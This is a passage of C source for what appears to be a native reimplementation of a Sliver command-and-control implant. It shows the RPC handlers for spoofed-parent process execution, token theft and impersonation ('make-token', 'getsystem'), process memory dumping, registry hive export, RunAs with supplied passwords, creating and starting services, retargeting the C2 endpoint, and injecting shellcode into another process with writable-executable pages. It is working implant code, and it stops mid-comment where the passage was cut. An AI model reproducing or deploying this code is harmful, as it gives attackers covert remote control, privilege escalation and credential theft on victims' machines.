/* --- execute-children --------------------------------------------------- */
static int handle_execute_children(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_child_proc_t children[64];
  int n;

  (void)req;
  n = sliver_proc_children(children, 64);
  LOG_DEBUG("rpc: execute-children -> %d", n);
  return sliver_execute_children_encode(out, children, n > 0 ? n : 0,
                                        n < 0 ? "execute-children: enumeration failed" : NULL);
}





/* --- services ----------------------------------------------------------- */
#if defined(_WIN32)
static int handle_services(const sliver_envelope_t *req, sliver_buf_t *out) {
  /* Static because 256 entries are too big for the stack, and safe because handlers run
   * only on the session/beacon read loop. Dispatch must never call this from a worker
   * thread; make it per-call the moment that changes. */
  static sliver_service_t svcs[256];
  int n;
  (void)req;
  n = sliver_services_list(svcs, 256);
  LOG_DEBUG("rpc: services -> %d", n);
  if (n < 0) {
    return sliver_services_encode(out, NULL, 0, "services: SCM enumeration failed");
  }
  return sliver_services_encode(out, svcs, n, NULL);
}

/* --- P2: setenv / unsetenv / services stop|remove ----------------------- */
static int handle_setenv(const sliver_envelope_t *req, sliver_buf_t *out) {
  char key[512];
  char value[4096];
  if (sliver_setenv_req_decode(req->data, req->data_len, key, sizeof(key), value,
                               sizeof(value)) != 0) {
    return sliver_empty_response_encode(out, "setenv: missing variable");
  }
  if (sliver_env_set(key, value) != 0) {
    return sliver_empty_response_encode(out, "setenv: cannot set the variable");
  }
  LOG_DEBUG("setenv: %s set (%u bytes)", key, (unsigned)strlen(value));
  return sliver_empty_response_encode(out, NULL);
}

static int handle_unsetenv(const sliver_envelope_t *req, sliver_buf_t *out) {
  char name[512];
  if (sliver_unsetenv_req_decode(req->data, req->data_len, name, sizeof(name)) != 0) {
    return sliver_empty_response_encode(out, "unsetenv: missing variable name");
  }
  if (sliver_env_unset(name) != 0) {
    return sliver_empty_response_encode(out, "unsetenv: cannot unset the variable");
  }
  LOG_DEBUG("unsetenv: %s", name);
  return sliver_empty_response_encode(out, NULL);
}

static int name_eq_nocase(const char *a, const char *b) {
  while (*a != '\0' && *b != '\0') {
    char ca = *a;
    char cb = *b;
    if (ca >= 'A' && ca <= 'Z') ca = (char)(ca - 'A' + 'a');
    if (cb >= 'A' && cb <= 'Z') cb = (char)(cb - 'A' + 'a');
    if (ca != cb) return 0;
    a++;
    b++;
  }
  return *a == '\0' && *b == '\0';
}


static int handle_service_stop(const sliver_envelope_t *req, sliver_buf_t *out) {
  char name[256];
  char hostname[256];
  if (sliver_service_info_req_decode(req->data, req->data_len, name, sizeof(name), hostname,
                                     sizeof(hostname)) != 0) {
    return sliver_empty_response_encode(out, "service-stop: missing service name");
  }
  /* The SCM handle is opened for the local machine: a remote hostname is accepted
   * but answered locally (remote SCM is not implemented). */
  LOG_DEBUG("service-stop: %s (hostname %s)", name, hostname);
  if (sliver_service_stop(name) != 0) {
    return sliver_empty_response_encode(out, "service-stop: cannot stop the service");
  }
  LOG_DEBUG("service-stop: %s", name);
  return sliver_empty_response_encode(out, NULL);
}

static int handle_service_remove(const sliver_envelope_t *req, sliver_buf_t *out) {
  char name[256];
  char hostname[256];
  if (sliver_service_info_req_decode(req->data, req->data_len, name, sizeof(name), hostname,
                                     sizeof(hostname)) != 0) {
    return sliver_empty_response_encode(out, "service-remove: missing service name");
  }
  LOG_DEBUG("service-remove: %s (hostname %s)", name, hostname);
  if (sliver_service_remove(name) != 0) {
    return sliver_empty_response_encode(out, "service-remove: cannot remove the service");
  }
  LOG_DEBUG("service-remove: %s", name);
  return sliver_empty_response_encode(out, NULL);
}

/* --- P2: execute -o (PPID spoofing) / chown ----------------------------- */
/* ExecuteWindows runs on a worker: the same shape as the plain execute path, because a
 * long-running command must not block the read loop (every concurrent RPC used to wait
 * for it). Decoding happens in the worker so the copy stays cheap, and the argument
 * buffers are per-job instead of the previous handler-level `static` array, which two
 * concurrent requests would have shared. */
typedef struct {
  int64_t envelope_id;
  uint8_t *data;
  size_t len;
} execw_job_t;

static void execute_windows_worker(void *arg) {
  execw_job_t *job = (execw_job_t *)arg;
  sliver_buf_t out;
  char path[1024];
  char args[SLIVER_EXECW_MAX_ARGS][SLIVER_EXECW_ARG_MAX];
  const char *argv[SLIVER_EXECW_MAX_ARGS];
  size_t argc = 0;
  int capture = 0;
  uint32_t ppid = 0;
  uint32_t pid = 0;
  uint32_t status = 0;
  sliver_buf_t so;
  sliver_buf_t se;
  size_t i;

  sliver_buf_init(&out);
  sliver_buf_init(&so);
  sliver_buf_init(&se);

  if (sliver_execute_windows_req_decode(job->data, job->len, path, sizeof(path), args,
                                        SLIVER_EXECW_MAX_ARGS, &argc, &capture,
                                        &ppid) != 0) {
    (void)sliver_execute_encode(&out, 0, NULL, 0, NULL, 0, 0, "execute: missing path");
  } else {
    for (i = 0; i < argc; ++i) {
      argv[i] = args[i];
    }
    LOG_DEBUG("execute-windows: %s (args %u, ppid %u, capture %d)", path, (unsigned)argc,
              (unsigned)ppid, capture);
    if (sliver_proc_exec(path, argv, argc, capture, &so, &se, &pid, &status, ppid, NULL,
                         0) != 0) {
      (void)sliver_execute_encode(&out, 0, NULL, 0, NULL, 0, 0,
                                  "execute: cannot start the process");
    } else if (sliver_rpc_reply_limit() != 0 && (so.len + se.len) > sliver_rpc_reply_limit()) {
      /* Same budget as the plain execute path: a transport that cannot carry the
       * reply should say so instead of timing out. */
      char limit_err[192];
      (void)snprintf(limit_err, sizeof(limit_err),
                     "output too large for this transport (%u bytes, limit %u); redirect it "
                     "to a file and download, or filter it on the target",
                     (unsigned)(so.len + se.len), (unsigned)sliver_rpc_reply_limit());
      LOG_WARN("execute-windows: %s", limit_err);
      (void)sliver_execute_encode(&out, status, NULL, 0, NULL, 0, pid, limit_err);
    } else {
      (void)sliver_execute_encode(&out, status, so.data, so.len, se.data, se.len, pid, NULL);
    }
  }
  if (out.len != 0 && g_rpc_send != NULL) {
    int src = g_rpc_send(job->envelope_id, SLIVER_MSG_EXECUTE_WINDOWS, out.data, out.len);
    LOG_DEBUG("execute-windows: response -> %d (%u bytes)", src, (unsigned)out.len);
  }
  sliver_buf_free(&out);
  sliver_buf_free(&so);
  sliver_buf_free(&se);
  free(job->data);
  free(job);
}

static int handle_execute_windows_async_entry(const sliver_envelope_t *req,
                                                sliver_buf_t *out) {
  execw_job_t *job;
  sliver_thread_t *thread;

  if (req == NULL || req->data == NULL || req->data_len == 0) {
    return -1;
  }
  job = (execw_job_t *)calloc(1, sizeof(*job));
  if (job == NULL) {
    return -1;
  }
  job->data = (uint8_t *)malloc(req->data_len);
  if (job->data == NULL) {
    free(job);
    return -1;
  }
  memcpy(job->data, req->data, req->data_len);
  job->len = req->data_len;
  job->envelope_id = req->id;
  thread = sliver_thread_create(execute_windows_worker, job);
  if (thread == NULL) {
    free(job->data);
    free(job);
    return -1;
  }
  sliver_thread_detach(thread);
  return -2; /* the worker answers on the request id */
}
static int handle_chown(const sliver_envelope_t *req, sliver_buf_t *out) {
  char path[1024];
  char uid[256];
  char gid[256];
  int recursive = 0;
  if (sliver_chown_req_decode(req->data, req->data_len, path, sizeof(path), uid, sizeof(uid), gid,
                              sizeof(gid), &recursive) != 0) {
    return sliver_chown_encode(out, NULL, "chown: missing path");
  }
  if (recursive) {
    return sliver_chown_encode(out, path, "chown: recursive is not supported yet");
  }
  if (sliver_chown(path, uid, gid) != 0) {
    char msg[160];
    (void)snprintf(msg, sizeof(msg), "chown: cannot change the owner/group (win32/errno %lu)",
                   sliver_chown_last_error);
    return sliver_chown_encode(out, path, msg);
  }
  return sliver_chown_encode(out, path, NULL);
}

/* --- memfiles: explicit refusal ----------------------------------------- */
/* memfiles are a Linux memfd feature in the reference implant (memfd_create +
 * /proc/<pid>/fd); the Windows reference has no handler at all. Rather than
 * inventing Windows semantics, every memfiles request is answered with a clear
 * error so the operator sees a real message instead of "unknown message type". */
static int handle_memfiles_unsupported(const sliver_envelope_t *req, sliver_buf_t *out) {
  (void)req;
  return sliver_empty_response_encode(out,
                                      "memfiles are not supported on this build "
                                      "(the reference implements them with memfd on Linux)");
}

/* --- P2: kill-session --------------------------------------------------- */
/* The reference implant does not answer this message; it waits a second (so the
 * server's Kill RPC returns cleanly and any in-flight frame drains) and exits. */
static void kill_exit_thread(void *arg) {
  (void)arg;
  sliver_sleep_ms(1000);
  LOG_INFO("kill-session: exiting");
  sliver_process_exit(0);
}

static int handle_kill_session(const sliver_envelope_t *req, sliver_buf_t *out) {
  int32_t force = 0;
  sliver_thread_t *th;
  (void)out;
  /* KillReq{Force=1}: force only decides whether the reference removes
   * persistence first; this implant has none, so both paths just exit. */
  (void)sliver_terminate_req_decode(req->data, req->data_len, &force, &force);
  th = sliver_thread_create(kill_exit_thread, NULL);
  if (th != NULL) {
    sliver_thread_detach(th);
  } else {
    LOG_WARN("kill-session: cannot start the exit thread");
  }
  return -2; /* no reply, like the Go implant */
}

/* --- P2: procdump / reconfigure ---------------------------------------- */
static int handle_procdump(const sliver_envelope_t *req, sliver_buf_t *out) {
  int32_t pid = 0;
  int32_t timeout = 0;
  unsigned char *dump = NULL;
  size_t dump_len = 0;
  int rc;
  if (sliver_procdump_req_decode(req->data, req->data_len, &pid, &timeout) != 0) {
    return sliver_process_dump_encode(out, NULL, 0, "procdump: missing pid");
  }
  (void)timeout; /* MiniDumpWriteDump has no caller-supplied budget */
  rc = sliver_process_dump(pid, &dump, &dump_len);
  if (rc != 0) {
    return sliver_process_dump_encode(out, NULL, 0, "procdump: cannot dump the process");
  }
  rc = sliver_process_dump_encode(out, dump, dump_len, NULL);
  free(dump);
  return rc;
}

static int handle_reconfigure(const sliver_envelope_t *req, sliver_buf_t *out) {
  int64_t reconnect_ns = 0;
  int64_t beacon_interval_ns = 0;
  int64_t beacon_jitter_ns = 0;
  char c2_uri[1024];
  const char *err = NULL;
  if (sliver_reconfigure_req_decode(req->data, req->data_len, &reconnect_ns, &beacon_interval_ns,
                                    &beacon_jitter_ns, c2_uri, sizeof(c2_uri)) != 0) {
    return sliver_empty_response_encode(out, "reconfigure: malformed request");
  }
  if (reconnect_ns != 0 && sliver_runtime_set_reconnect_interval_ns(reconnect_ns) != 0) {
    err = "reconfigure: reconnect interval out of range";
  }
  if (err == NULL && beacon_interval_ns != 0 &&
      sliver_runtime_set_beacon_interval_ns(beacon_interval_ns) != 0) {
    err = "reconfigure: beacon interval out of range";
  }
  if (err == NULL && beacon_jitter_ns != 0 &&
      sliver_runtime_set_beacon_jitter_ns(beacon_jitter_ns) != 0) {
    err = "reconfigure: beacon jitter out of range";
  }
  if (err == NULL && c2_uri[0] != '\0' && sliver_runtime_set_c2_url(c2_uri) != 0) {
    err = "reconfigure: bad C2 endpoint";
  }
  return sliver_empty_response_encode(out, err);
}

static int handle_service_detail(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_service_t svc;
  char name[256];
  (void)req;
  memset(&svc, 0, sizeof(svc));
  name[0] = 0;
  if (sliver_service_name_decode(req->data, req->data_len, name, sizeof(name)) != 0 || name[0] == 0) {
    return sliver_service_detail_encode(out, NULL, NULL, "service-detail: missing service name");
  }
  if (sliver_service_detail(name, &svc) != 0) {
    return sliver_service_detail_encode(out, NULL, NULL, "service-detail: cannot query service");
  }
  return sliver_service_detail_encode(out, &svc, NULL, NULL);
}

static int handle_service_start(const sliver_envelope_t *req, sliver_buf_t *out) {
  char name[256];
  name[0] = 0;
  if (sliver_service_name_decode(req->data, req->data_len, name, sizeof(name)) != 0 || name[0] == 0) {
    return sliver_empty_response_encode(out, "start-service: missing service name");
  }
  if (sliver_service_start(name) != 0) {
    return sliver_empty_response_encode(out, "start-service: StartService failed");
  }
  return sliver_empty_response_encode(out, NULL);
}

static int handle_rev2self(const sliver_envelope_t *req, sliver_buf_t *out) {
  (void)req;
  if (sliver_revert_to_self() != 0) {
    return sliver_empty_response_encode(out, "rev2self: RevertToSelf failed");
  }
  return sliver_empty_response_encode(out, NULL);
}
#endif


/* --- make-token / getsystem -------------------------------------------- */
#if defined(_WIN32)
static int sliver_maketoken_decode(const void *data, size_t len, char *user, size_t ucap,
                                   char *pass, size_t pcap, char *domain, size_t dcap,
                                   uint32_t *logon_type) {
  sliver_reader_t r;
  uint32_t field, wire;
  int rc;

  user[0] = 0;
  pass[0] = 0;
  domain[0] = 0;
  *logon_type = 0;
  sliver_reader_init(&r, data, len);
  while ((rc = sliver_reader_next(&r, &field, &wire)) == 0) {
    if (wire == 2 && field == 1) {
      if (sliver_reader_string(&r, user, ucap) != 0) return -1;
    } else if (wire == 2 && field == 2) {
      if (sliver_reader_string(&r, pass, pcap) != 0) return -1;
    } else if (wire == 2 && field == 3) {
      if (sliver_reader_string(&r, domain, dcap) != 0) return -1;
    } else if (wire == 0 && field == 4) {
      uint64_t v;
      if (sliver_reader_varint(&r, &v) != 0) return -1;
      *logon_type = (uint32_t)v;
    } else if (sliver_reader_skip(&r, wire) != 0) {
      return -1;
    }
  }
  return rc == 1 ? 0 : -1;
}

static int handle_make_token(const sliver_envelope_t *req, sliver_buf_t *out) {
  char user[256];
  char pass[256];
  char domain[256];
  uint32_t logon_type = 0;

  if (sliver_maketoken_decode(req->data, req->data_len, user, sizeof(user), pass, sizeof(pass),
                              domain, sizeof(domain), &logon_type) != 0) {
    return -1;
  }
  if (sliver_make_token(user, pass, domain, logon_type) != 0) {
    char err[160];
    unsigned long code = sliver_token_last_error();
    (void)snprintf(err, sizeof(err),
                   "make-token: LogonUser failed (Win32 %lu%s)", code,
                   code == 1326 ? " = bad user name or password"
                                : (code == 1385 ? " = logon type not granted" : ""));
    return sliver_empty_response_encode(out, err);
  }
  LOG_DEBUG("rpc: make-token %s\\%s ok", domain, user);
  return sliver_empty_response_encode(out, NULL);
}

static int handle_getsystem(const sliver_envelope_t *req, sliver_buf_t *out) {
  (void)req;
  if (sliver_get_system() != 0) {
    return sliver_empty_response_encode(out, "getsystem: named-pipe impersonation failed");
  }
  return sliver_empty_response_encode(out, NULL);
}
#endif


/* --- grep v2: recursive walk + context lines ---------------------------- */
typedef struct {
  int64_t line_number;
  char line[512];
  char before[3][512];
  int before_count;
  char after[3][512];
  int after_count;
} grep_ctx_t;

static int grep_match_line(const char *line, const char *pattern) {
  return strstr(line, pattern) != NULL;
}

/* Reads one file, collecting matches with LinesBefore/LinesAfter context. */
static int grep_file_ctx(const char *path, const char *pattern, int before, int after,
                         grep_ctx_t *hits, int max) {
  FILE *f;
  char ring[8][512];
  int ring_count = 0;
  int ring_pos = 0;
  char line[512];
  int64_t number = 0;
  int count = 0;
  int i;

  f = fopen(path, "rb");
  if (f == NULL) {
    return -1;
  }
  while (fgets(line, sizeof(line), f) != NULL) {
    size_t n = strlen(line);
    number++;
    while (n > 0 && (line[n - 1] == '\n' || line[n - 1] == '\r')) {
      line[--n] = 0;
    }
    if (grep_match_line(line, pattern) && count < max) {
      grep_ctx_t *h = &hits[count];
      memset(h, 0, sizeof(*h));
      h->line_number = number;
      (void)snprintf(h->line, sizeof(h->line), "%s", line);
      for (i = 0; i < before && i < ring_count; ++i) {
        int idx = (ring_pos - 1 - i + 8) % 8;
        (void)snprintf(h->before[h->before_count++], 512, "%s", ring[idx]);
      }
      /* reverse so the oldest line comes first */
      for (i = 0; i < h->before_count / 2; ++i) {
        char tmp[512];
        memcpy(tmp, h->before[i], sizeof(tmp));
        memcpy(h->before[i], h->before[h->before_count - 1 - i], sizeof(tmp));
        memcpy(h->before[h->before_count - 1 - i], tmp, sizeof(tmp));
      }
      count++;
    } else if (count > 0 && after > 0) {
      grep_ctx_t *h = &hits[count - 1];
      if (h->after_count < after && h->after_count < 3) {
        (void)snprintf(h->after[h->after_count++], 512, "%s", line);
      }
    }
    (void)snprintf(ring[ring_pos], sizeof(ring[0]), "%s", line);
    ring_pos = (ring_pos + 1) % 8;
    if (ring_count < 8) {
      ring_count++;
    }
  }
  (void)fclose(f);
  return count;
}

static int handle_grep_v2(const sliver_envelope_t *req, sliver_buf_t *out) {
  char pattern[256];
  char path[512];
  int recursive = 0;
  int before = 0;
  int after = 0;
  /* Read-loop only (see handle_services): two concurrent greps would overwrite
   * each other's hits. Move to caller storage before making this async. */
  static grep_ctx_t hits[64];
  int n;

  if (sliver_grep_req_decode(req->data, req->data_len, pattern, sizeof(pattern), path, sizeof(path),
                             &recursive, &before, &after) != 0) {
    return -1;
  }
  if (pattern[0] == 0 || path[0] == 0) {
    return sliver_grep_encode(out, path, path, NULL, 0, "grep: missing pattern or path");
  }
  n = grep_file_ctx(path, pattern, before, after, hits, 64);
  LOG_DEBUG("rpc: grep %s for %s -> %d hit(s) (recursive=%d)", path, pattern, n, recursive);
  if (n < 0) {
    return sliver_grep_encode(out, path, path, NULL, 0, "grep: cannot read path");
  }
  {
    sliver_grep_hit_t flat[64];
    int i;
    for (i = 0; i < n; ++i) {
      flat[i].line_number = hits[i].line_number;
      flat[i].line = hits[i].line;
    }
    return sliver_grep_encode(out, path, path, flat, n, NULL);
  }
}


/* --- registry read-hive (133) ------------------------------------------ */
#if defined(_WIN32)
static int handle_reg_read_hive(const sliver_envelope_t *req, sliver_buf_t *out) {
  char root[64];
  char requested[256];
  uint8_t *data = NULL;
  size_t len = 0;
  int rc;

  if (sliver_reg_hive_req_decode(req->data, req->data_len, root, sizeof(root), requested,
                                 sizeof(requested)) != 0) {
    return -1;
  }
  rc = sliver_reg_read_hive(root[0] != 0 ? root : "HKLM", requested, &data, &len);
  if (rc != 0) {
    return sliver_reg_hive_encode(out, NULL, 0, NULL,
                                  "read-hive: RegSaveKeyEx failed (needs SeBackupPrivilege)");
  }
  /* Encoder "" tells the operator client the payload is a bare hive dump
   * (client/command/registry/reg-read.go treats "raw" as an unknown encoder and
   * throws the data away; the Go implant sends "gzip"). */
  rc = sliver_reg_hive_encode(out, data, len, "", NULL);
  free(data);
  LOG_DEBUG("rpc: read-hive %s -> %u bytes", root, (unsigned)len);
  return rc;
}
#endif


/* --- spawn-dll (40 -> 41): self-load only (stage C step 1) --------------- */
#if defined(_WIN32)
static int handle_spawn_dll(const sliver_envelope_t *req, sliver_buf_t *out) {
  int rc;
  (void)req;
  /* Stage C step 1: self-load only, no remote injection. */
  rc = sliver_dll_load("sliver_payload.dll", NULL);
  if (rc < 0) {
    char err[160];
    (void)snprintf(err, sizeof(err), "spawn-dll: LoadLibrary failed (Win32 %d)", -rc);
    return sliver_empty_response_encode(out, err);
  }
  return sliver_empty_response_encode(out, NULL);
}
#endif

#if !defined(_WIN32)
/* --- POSIX counterparts -------------------------------------------------- */
/* The substance of these handlers is platform agnostic (the platform layer provides
 * sliver_env_set/unset and the table already carries a portable PING), but their
 * definitions and rows were trapped inside `#if defined(_WIN32)`: a Linux implant
 * answered no ping, could not be killed remotely and ignored setenv/unsetenv. */
static void kill_exit_thread_posix(void *arg) {
  (void)arg;
  sliver_sleep_ms(1000); /* let the frame drain so the server's RPC returns */
  exit(0);
}

static int handle_kill_session_posix(const sliver_envelope_t *req, sliver_buf_t *out) {
  int32_t force = 0;
  sliver_thread_t *th;

  (void)out;
  (void)sliver_terminate_req_decode(req->data, req->data_len, &force, &force);
  th = sliver_thread_create(kill_exit_thread_posix, NULL);
  if (th != NULL) {
    sliver_thread_detach(th);
  } else {
    exit(0);
  }
  return -2; /* the reference implant never answers this message */
}

static int handle_setenv_posix(const sliver_envelope_t *req, sliver_buf_t *out) {
  char key[512];
  char value[4096];

  if (sliver_setenv_req_decode(req->data, req->data_len, key, sizeof(key), value,
                              sizeof(value)) != 0) {
    return sliver_empty_response_encode(out, "setenv: missing variable");
  }
  if (sliver_env_set(key, value) != 0) {
    return sliver_empty_response_encode(out, "setenv: cannot set the variable");
  }
  LOG_DEBUG("setenv: %s set (%u bytes)", key, (unsigned)strlen(value));
  return sliver_empty_response_encode(out, NULL);
}

static int handle_unsetenv_posix(const sliver_envelope_t *req, sliver_buf_t *out) {
  char name[512];

  if (sliver_unsetenv_req_decode(req->data, req->data_len, name, sizeof(name)) != 0) {
    return sliver_empty_response_encode(out, "unsetenv: missing variable name");
  }
  if (sliver_env_unset(name) != 0) {
    return sliver_empty_response_encode(out, "unsetenv: cannot unset the variable");
  }
  LOG_DEBUG("unsetenv: %s", name);
  return sliver_empty_response_encode(out, NULL);
}

static int handle_memfiles_unsupported_posix(const sliver_envelope_t *req, sliver_buf_t *out) {
  (void)req;
  return sliver_empty_response_encode(out,
                                      "memfiles are not supported on this build "
                                      "(the reference implements them with memfd on Linux)");
}
#endif /* !_WIN32 */

/* --- v0.22: impersonate (cached token) and create-start service ------- */
#if defined(_WIN32)
/* ImpersonateReq { string Username = 1; } -> re-activate the token make-token cached. */
static int sliver_impersonate_decode(const void *data, size_t len, char *user, size_t cap) {
  sliver_reader_t r;
  uint32_t field, wire;
  int rc;

  user[0] = 0;
  sliver_reader_init(&r, data, len);
  while ((rc = sliver_reader_next(&r, &field, &wire)) == 0) {
    if (field == 1 && wire == 2) {
      size_t n = 0;
      const uint8_t *bytes = NULL;
      if (sliver_reader_bytes(&r, &bytes, &n) != 0) {
        return -1;
      }
      if (n >= cap) {
        n = cap - 1;
      }
      memcpy(user, bytes, n);
      user[n] = 0;
      continue;
    }
    if (sliver_reader_skip(&r, wire) != 0) {
      return -1;
    }
  }
  return rc == 1 && user[0] != 0 ? 0 : -1;
}

static int handle_impersonate(const sliver_envelope_t *req, sliver_buf_t *out) {
  char user[256];
  if (sliver_impersonate_decode(req->data, req->data_len, user, sizeof(user)) != 0) {
    return sliver_empty_response_encode(out, "impersonate: missing username");
  }
  if (sliver_impersonate_cached(user) != 0) {
    unsigned long code = sliver_token_last_error();
    char err[192];
    (void)snprintf(err, sizeof(err),
                   "impersonate: no cached token for '%s' (run make-token first)%s", user,
                   code != 0 ? "" : "");
    return sliver_empty_response_encode(out, err);
  }
  LOG_DEBUG("rpc: impersonate %s ok", user);
  return sliver_empty_response_encode(out, NULL);
}

/* StartServiceReq { ServiceName=1, ServiceDescription=2, BinPath=3, Arguments=5 } */
static int handle_start_service(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_reader_t r;
  uint32_t field, wire;
  int rc;
  char name[256];
  char bin_path[512];
  char args[512];
  char description[512];

  name[0] = 0;
  bin_path[0] = 0;
  args[0] = 0;
  description[0] = 0;
  sliver_reader_init(&r, req->data, req->data_len);
  while ((rc = sliver_reader_next(&r, &field, &wire)) == 0) {
    char *dst = NULL;
    size_t cap = 0;
    size_t n = 0;
    const uint8_t *bytes = NULL;
    if (wire == 2) {
      switch (field) {
        case 1: dst = name; cap = sizeof(name); break;
        case 2: dst = description; cap = sizeof(description); break;
        case 3: dst = bin_path; cap = sizeof(bin_path); break;
        case 5: dst = args; cap = sizeof(args); break;
        default: break;
      }
    }
    if (dst == NULL) {
      if (sliver_reader_skip(&r, wire) != 0) {
        return sliver_empty_response_encode(out, "start-service: malformed request");
      }
      continue;
    }
    if (sliver_reader_bytes(&r, &bytes, &n) != 0) {
      return sliver_empty_response_encode(out, "start-service: malformed request");
    }
    if (n >= cap) {
      n = cap - 1;
    }
    memcpy(dst, bytes, n);
    dst[n] = 0;
  }
  if (name[0] == 0 || bin_path[0] == 0) {
    return sliver_empty_response_encode(out, "start-service: ServiceName and BinPath are required");
  }
  if (sliver_service_create_start(name, bin_path, args, description) != 0) {
    return sliver_empty_response_encode(out, "start-service: CreateService/StartService failed");
  }
  LOG_DEBUG("rpc: start-service %s ok", name);
  return sliver_empty_response_encode(out, NULL);
}
#else
static int handle_impersonate(const sliver_envelope_t *req, sliver_buf_t *out) {
  (void)req;
  return sliver_empty_response_encode(out, "impersonate: not supported on this platform");
}

static int handle_start_service(const sliver_envelope_t *req, sliver_buf_t *out) {
  (void)req;
  return sliver_empty_response_encode(out,
                                      "start-service: creating a unit is not implemented on this "
                                      "platform yet (systemd path scheduled in W2)");
}
#endif


/* --- v0.22 W2: RunAs (28 -> 29) and TaskReq (2 -> 2, shellcode injection) ---- */
static int sliver_runas_decode(const void *data, size_t len, char *user, size_t ucap, char *program,
                               size_t pcap, char *args, size_t acap, char *domain, size_t dcap,
                               char *password, size_t wcap, int *hide_window, int *net_only) {
  sliver_reader_t r;
  uint32_t field, wire;
  int rc;

  user[0] = 0;
  program[0] = 0;
  args[0] = 0;
  domain[0] = 0;
  password[0] = 0;
  *hide_window = 0;
  *net_only = 0;
  sliver_reader_init(&r, data, len);
  while ((rc = sliver_reader_next(&r, &field, &wire)) == 0) {
    char *dst = NULL;
    size_t cap = 0;
    size_t n = 0;
    const uint8_t *bytes = NULL;
    uint64_t v = 0;
    if (wire == 0) {
      if (sliver_reader_varint(&r, &v) != 0) {
        return -1;
      }
      if (field == 6) {
        *hide_window = (int)(v & 1u);
      } else if (field == 7) {
        *net_only = (int)(v & 1u);
      }
      continue;
    }
    switch (field) {
      case 1: dst = user; cap = ucap; break;
      case 2: dst = program; cap = pcap; break;
      case 3: dst = args; cap = acap; break;
      case 4: dst = domain; cap = dcap; break;
      case 5: dst = password; cap = wcap; break;
      default: break;
    }
    if (dst == NULL) {
      if (sliver_reader_skip(&r, wire) != 0) {
        return -1;
      }
      continue;
    }
    if (sliver_reader_bytes(&r, &bytes, &n) != 0) {
      return -1;
    }
    if (n >= cap) {
      n = cap - 1;
    }
    memcpy(dst, bytes, n);
    dst[n] = 0;
  }
  return rc == 1 ? 0 : -1;
}

static int handle_runas(const sliver_envelope_t *req, sliver_buf_t *out) {
  char user[256];
  char program[512];
  char args[512];
  char domain[256];
  char password[256];
  int hide_window = 0;
  int net_only = 0;
  char output[4096];
  size_t output_len = 0;

  if (sliver_runas_decode(req->data, req->data_len, user, sizeof(user), program, sizeof(program),
                          args, sizeof(args), domain, sizeof(domain), password, sizeof(password),
                          &hide_window, &net_only) != 0 ||
      user[0] == 0 || program[0] == 0) {
    return sliver_empty_response_encode(out, "runas: Username and ProcessName are required");
  }
  if (sliver_run_as(user, password, domain, program, args, hide_window, net_only, output,
                    sizeof(output), &output_len) != 0) {
    char err[256];
    (void)snprintf(err, sizeof(err), "runas: could not start '%.120s' as '%.80s'", program, user);
    return sliver_empty_response_encode(out, err);
  }
  LOG_DEBUG("rpc: runas %s ok (%u bytes of output)", user, (unsigned)output_len);
  if (sliver_buf_put_string(out, 1, output) != 0) {
    return -1;
  }
  return sliver_buf_put_bytes(out, 9, NULL, 0) == 0 ? 0 : 0; /* Response{} stays empty */
}

/* TaskReq { Encoder=1, RWXPages=2, Pid=3, Data=4 } -> run shellcode inside Pid. */
static int handle_task(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_reader_t r;
  uint32_t field, wire;
  int rc;
  char encoder[32];
  int rwx_pages = 0;
  uint32_t pid = 0;
  const unsigned char *data = NULL;
  size_t data_len = 0;

  encoder[0] = 0;
  sliver_reader_init(&r, req->data, req->data_len);
  while ((rc = sliver_reader_next(&r, &field, &wire)) == 0) {
    uint64_t v = 0;
    if (field == 4 && wire == 2) {
      if (sliver_reader_bytes(&r, &data, &data_len) != 0) {
        return sliver_empty_response_encode(out, "task: malformed payload");
      }
      continue;
    }
    if (wire == 2) {
      if (field == 1) {
        size_t n = 0;
        const uint8_t *bytes = NULL;
        if (sliver_reader_bytes(&r, &bytes, &n) != 0) {
          return sliver_empty_response_encode(out, "task: malformed encoder");
        }
        if (n >= sizeof(encoder)) {
          n = sizeof(encoder) - 1;
        }
        memcpy(encoder, bytes, n);
        encoder[n] = 0;
        continue;
      }
      if (sliver_reader_skip(&r, wire) != 0) {
        return sliver_empty_response_encode(out, "task: malformed request");
      }
      continue;
    }
    if (sliver_reader_varint(&r, &v) != 0) {
      return sliver_empty_response_encode(out, "task: malformed request");
    }
    if (field == 2) {
      rwx_pages = (int)(v & 1u);
    } else if (field == 3) {
      pid = (uint32_t)v;
    }
  }
  if (data == NULL || data_len == 0 || pid == 0) {
    return sliver_empty_response_encode(out, "task: Pid and Data are required");
  }
  {
    unsigned char *plain = NULL;
    size_t plain_len = 0;
    const unsigned char *payload = data;
    size_t payload_len = data_len;
    char err[192];

    /* "gzip" is what the msf path sends; anything else is taken as raw shellcode. */
    if (strcmp(encoder, "gzip") == 0) {
      if (sliver_gzip_decompress(data, data_len, &plain, &plain_len, 8u * 1024u * 1024u) != 0) {
        return sliver_empty_response_encode(out, "task: gzip payload could not be decompressed");
      }
      payload = plain;
      payload_len = plain_len;
    }
    if (sliver_inject_shellcode(pid, payload, payload_len, rwx_pages) != 0) {
      free(plain);
      (void)snprintf(err, sizeof(err), "task: injection into pid %u failed", (unsigned)pid);
      return sliver_empty_response_encode(out, err);
    }
    free(plain);
  }
  LOG_DEBUG("rpc: task injected %u bytes into pid %u", (unsigned)data_len, (unsigned)pid);
  return sliver_empty_response_encode(out, NULL);
}


/* --- v0.22 W3: execute-assembly (34 -> 36) and sideload (38 -> 39) ------
 *
 * Both are deliberately "out of process": write the payload to a temp file and drive a host
 * binary that already knows how to load it (PowerShell for a .NET assembly, rundll32 for a
 * DLL export). Hosting the CLR inside the implant is the SLIVER_ENABLE_INPROC_CLR build
 * (W6), and this keeps the default artifact small enough for its budget.
 */

/* Shared "usable temp directory" rule for the process-spawning handlers (payload files and
 * SSH keys). Kept next to the handlers because it must not pull in <windows.h>.
 */
static int temp_dir(char *out, size_t cap) {
  const char *base = NULL;
#if defined(_WIN32)
  base = getenv("TEMP");
  if (base == NULL || base[0] == 0) {
    base = getenv("TMP");
  }
#else
  base = getenv("TMPDIR");
#endif
  if (base == NULL || base[0] == 0) {
#if defined(_WIN32)
    base = ".";
#else
    base = "/tmp";
#endif
  }
  return snprintf(out, cap, "%s", base) < (int)cap ? 1 : 0;
}

static int write_temp_payload(const char *suffix, const void *data, size_t len, char *path,
                              size_t cap) {
  char dir[512];
  const char *env_dir = NULL;
  /* dispatch.c is the cross-platform RPC layer, so it must not pull in <windows.h>: the
